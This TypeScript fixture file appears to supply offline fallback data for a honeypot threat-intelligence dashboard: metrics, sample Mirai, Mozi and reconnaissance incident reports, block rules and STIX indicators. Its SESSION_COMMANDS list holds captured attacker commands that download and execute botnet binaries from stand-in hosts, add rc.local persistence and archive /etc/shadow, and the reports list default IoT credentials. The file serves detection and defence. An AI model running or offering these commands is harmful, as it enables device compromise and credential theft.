import type { PipelineMetrics, ScenarioType, ThreatIntelReport } from "../types";

export const FALLBACK_METRICS: PipelineMetrics = {
  total_sessions: 120,
  noise_dropped: 110,
  escalated_to_llm: 10,
  noise_filtered_pct: 91.7,
  ml_latency_ms: 54.76,
  avg_ms_per_session: 0.456,
  pure_llm_tokens_est: 84000,
  hybrid_tokens_est: 7000,
  token_cost_saved_pct: 91.7,
  unique_dna_clusters: 3,
  pydantic_schema_pass_pct: 100.0,
};

export const FALLBACK_THREATS: ThreatIntelReport[] = [
  {
    session_id: "hp-0015",
    src_ip: "192.168.56.101",
    severity: "CRITICAL",
    ml_risk_score: 0.96,
    ml_override_locked: true,
    behavioral_dna: "Mirai-Dropper DNA #1",
    dna_fingerprint: "a8f4c19d2b7e",
    attack_summary:
      "Post-compromise Mirai-ARM7 dropper executed after root:vizxv login. Attacker fetched ELF binary from staging host, marked executable, and attempted /tmp execution on iot-cam-01.",
    mitre_techniques: [
      { technique_id: "T1110", name: "Brute Force", tactic: "Credential Access" },
      { technique_id: "T1059.004", name: "Unix Shell", tactic: "Execution" },
      { technique_id: "T1105", name: "Ingress Tool Transfer", tactic: "Command and Control" },
    ],
    iocs: {
      attacker_ip: "192.168.56.101",
      credentials_tried: ["root:vizxv", "admin:admin"],
      payload_urls: ["http://198.51.100.44/bins/mirai.arm7"],
      targeted_sensor: "iot-cam-01",
    },
    iptables_rule: "iptables -A INPUT -s 192.168.56.101 -j DROP",
    fail2ban_hint: "[cowrie] enabled = true | bantime = 86400 | maxretry = 2",
    adaptive_decoy_hint:
      "Mount fake /tmp/busybox with delayed 404 on mirai.arm7 to capture secondary C2 fallback URLs.",
    stix_bundle: {
      type: "bundle",
      id: "bundle--7f3a1c2e-9b41-4a0b-9e8d-112233445566",
      objects: [
        {
          type: "indicator",
          spec_version: "2.1",
          id: "indicator--8a9b0c1d-2e3f-4a5b-8c7d-998877665544",
          name: "Mirai-Dropper DNA #1 (192.168.56.101)",
          pattern: "[ipv4-addr:value = '192.168.56.101'] OR [url:value = 'http://198.51.100.44/bins/mirai.arm7']",
          pattern_type: "stix",
        },
      ],
    },
    engine_used: "Deterministic-Offline-Fallback",
  },
  {
    session_id: "hp-0042",
    src_ip: "192.168.56.108",
    severity: "CRITICAL",
    ml_risk_score: 0.94,
    ml_override_locked: true,
    behavioral_dna: "Mirai-Dropper DNA #1",
    dna_fingerprint: "a8f4c19d2b7e",
    attack_summary:
      "Rotated source IP matching Mirai-Dropper DNA #1. Compromised Telnet/SSH shell, downloaded MIPS variant payload, and attempted chmod +x persistence.",
    mitre_techniques: [
      { technique_id: "T1110", name: "Brute Force", tactic: "Credential Access" },
      { technique_id: "T1059.004", name: "Unix Shell", tactic: "Execution" },
      { technique_id: "T1105", name: "Ingress Tool Transfer", tactic: "Command and Control" },
    ],
    iocs: {
      attacker_ip: "192.168.56.108",
      credentials_tried: ["root:xc3511"],
      payload_urls: ["http://198.51.100.44/bins/mirai.mips"],
      targeted_sensor: "iot-router-02",
    },
    iptables_rule: "iptables -A INPUT -s 192.168.56.108 -j DROP",
    fail2ban_hint: "[cowrie] enabled = true | bantime = 86400 | maxretry = 2",
    adaptive_decoy_hint:
      "Expose realistic /proc/cpuinfo (MIPS 24Kc) in Cowrie honeyfs to trigger architecture-specific stage-2 droppers.",
    stix_bundle: {
      type: "bundle",
      id: "bundle--4b2c9d1e-5a6b-4c7d-8e9f-001122334455",
      objects: [
        {
          type: "indicator",
          spec_version: "2.1",
          id: "indicator--1a2b3c4d-5e6f-4a7b-8c9d-112233445500",
          name: "Mirai-Dropper DNA #1 (192.168.56.108)",
          pattern: "[ipv4-addr:value = '192.168.56.108'] OR [url:value = 'http://198.51.100.44/bins/mirai.mips']",
          pattern_type: "stix",
        },
      ],
    },
    engine_used: "Deterministic-Offline-Fallback",
  },
  {
    session_id: "hp-0067",
    src_ip: "192.168.56.114",
    severity: "CRITICAL",
    ml_risk_score: 0.91,
    ml_override_locked: true,
    behavioral_dna: "Mozi-Persistence DNA #2",
    dna_fingerprint: "f3e9b71c4d02",
    attack_summary:
      "Mozi P2P botnet persistence sequence detected. Attacker modified /etc/rc.local and pulled DHT bootstrap binary via curl.",
    mitre_techniques: [
      { technique_id: "T1059.004", name: "Unix Shell", tactic: "Execution" },
      { technique_id: "T1543", name: "Create or Modify System Process", tactic: "Persistence" },
      { technique_id: "T1105", name: "Ingress Tool Transfer", tactic: "Command and Control" },
    ],
    iocs: {
      attacker_ip: "192.168.56.114",
      credentials_tried: ["root:admin123"],
      payload_urls: ["http://203.0.113.77/mozi.m"],
      targeted_sensor: "iot-nvr-03",
    },
    iptables_rule: "iptables -A INPUT -s 192.168.56.114 -j DROP",
    fail2ban_hint: "[cowrie] enabled = true | bantime = 86400 | maxretry = 2",
    adaptive_decoy_hint:
      "Make /etc/rc.local writable in Cowrie honeyfs and log subsequent cron/systemd writes.",
    stix_bundle: {
      type: "bundle",
      id: "bundle--9c8d7e6f-5a4b-4c3d-8e2f-1234567890ab",
      objects: [
        {
          type: "indicator",
          spec_version: "2.1",
          id: "indicator--0f1e2d3c-4b5a-4968-8776-655443322110",
          name: "Mozi-Persistence DNA #2 (192.168.56.114)",
          pattern: "[ipv4-addr:value = '192.168.56.114'] OR [url:value = 'http://203.0.113.77/mozi.m']",
          pattern_type: "stix",
        },
      ],
    },
    engine_used: "Deterministic-Offline-Fallback",
  },
  {
    session_id: "hp-0089",
    src_ip: "192.168.56.122",
    severity: "CRITICAL",
    ml_risk_score: 0.89,
    ml_override_locked: true,
    behavioral_dna: "IoT-Recon-Exfil DNA #3",
    dna_fingerprint: "c41d88a0e519",
    attack_summary:
      "Post-login reconnaissance & credential harvesting. Attacker enumerated /etc/passwd, uname -a, and /proc/net/tcp before staging exfil archive.",
    mitre_techniques: [
      { technique_id: "T1082", name: "System Information Discovery", tactic: "Discovery" },
      { technique_id: "T1003", name: "OS Credential Dumping", tactic: "Credential Access" },
    ],
    iocs: {
      attacker_ip: "192.168.56.122",
      credentials_tried: ["support:support"],
      payload_urls: [],
      targeted_sensor: "iot-cam-01",
    },
    iptables_rule: "iptables -A INPUT -s 192.168.56.122 -j DROP",
    fail2ban_hint: "[cowrie] enabled = true | bantime = 43200 | maxretry = 3",
    adaptive_decoy_hint:
      "Seed canary SSH keys in /root/.ssh/authorized_keys to track lateral reuse attempts.",
    stix_bundle: {
      type: "bundle",
      id: "bundle--11223344-5566-4778-899a-bcdef0123456",
      objects: [
        {
          type: "indicator",
          spec_version: "2.1",
          id: "indicator--66554433-2211-4009-8877-665544332211",
          name: "IoT-Recon-Exfil DNA #3 (192.168.56.122)",
          pattern: "[ipv4-addr:value = '192.168.56.122']",
          pattern_type: "stix",
        },
      ],
    },
    engine_used: "Deterministic-Offline-Fallback",
  },
];

export const SESSION_COMMANDS: Record<string, string[]> = {
  "hp-0015": [
    "enable",
    "system",
    "shell",
    "cd /tmp || cd /var/run || cd /mnt",
    "wget http://198.51.100.44/bins/mirai.arm7 -O /tmp/.m",
    "chmod +x /tmp/.m && /tmp/.m arm7",
  ],
  "hp-0042": [
    "sh",
    "cd /tmp",
    "wget http://198.51.100.44/bins/mirai.mips -O /tmp/.x",
    "chmod 777 /tmp/.x && /tmp/.x mips",
  ],
  "hp-0067": [
    "cd /var/tmp",
    "curl -s http://203.0.113.77/mozi.m -o /var/tmp/mozi",
    "chmod +x /var/tmp/mozi",
    "echo '/var/tmp/mozi &' >> /etc/rc.local",
  ],
  "hp-0089": [
    "uname -a && cat /proc/cpuinfo | head -n 5",
    "cat /etc/passwd",
    "cat /proc/net/tcp",
    "tar -czf /tmp/.recon.tgz /etc/passwd /etc/shadow 2>/dev/null",
  ],
};

export function buildFallbackReplay(scenario: ScenarioType, srcIp: string): ThreatIntelReport {
  const id = `hp-live-${Math.random().toString(16).slice(2, 8)}`;
  if (scenario === "Mozi-Botnet") {
    return {
      ...FALLBACK_THREATS[2],
      session_id: id,
      src_ip: srcIp,
      iocs: { ...FALLBACK_THREATS[2].iocs, attacker_ip: srcIp },
      iptables_rule: `iptables -A INPUT -s ${srcIp} -j DROP`,
    };
  }
  if (scenario === "IoT-Recon") {
    return {
      ...FALLBACK_THREATS[3],
      session_id: id,
      src_ip: srcIp,
      iocs: { ...FALLBACK_THREATS[3].iocs, attacker_ip: srcIp },
      iptables_rule: `iptables -A INPUT -s ${srcIp} -j DROP`,
    };
  }
  return {
    ...FALLBACK_THREATS[0],
    session_id: id,
    src_ip: srcIp,
    iocs: { ...FALLBACK_THREATS[0].iocs, attacker_ip: srcIp },
    iptables_rule: `iptables -A INPUT -s ${srcIp} -j DROP`,
  };
}
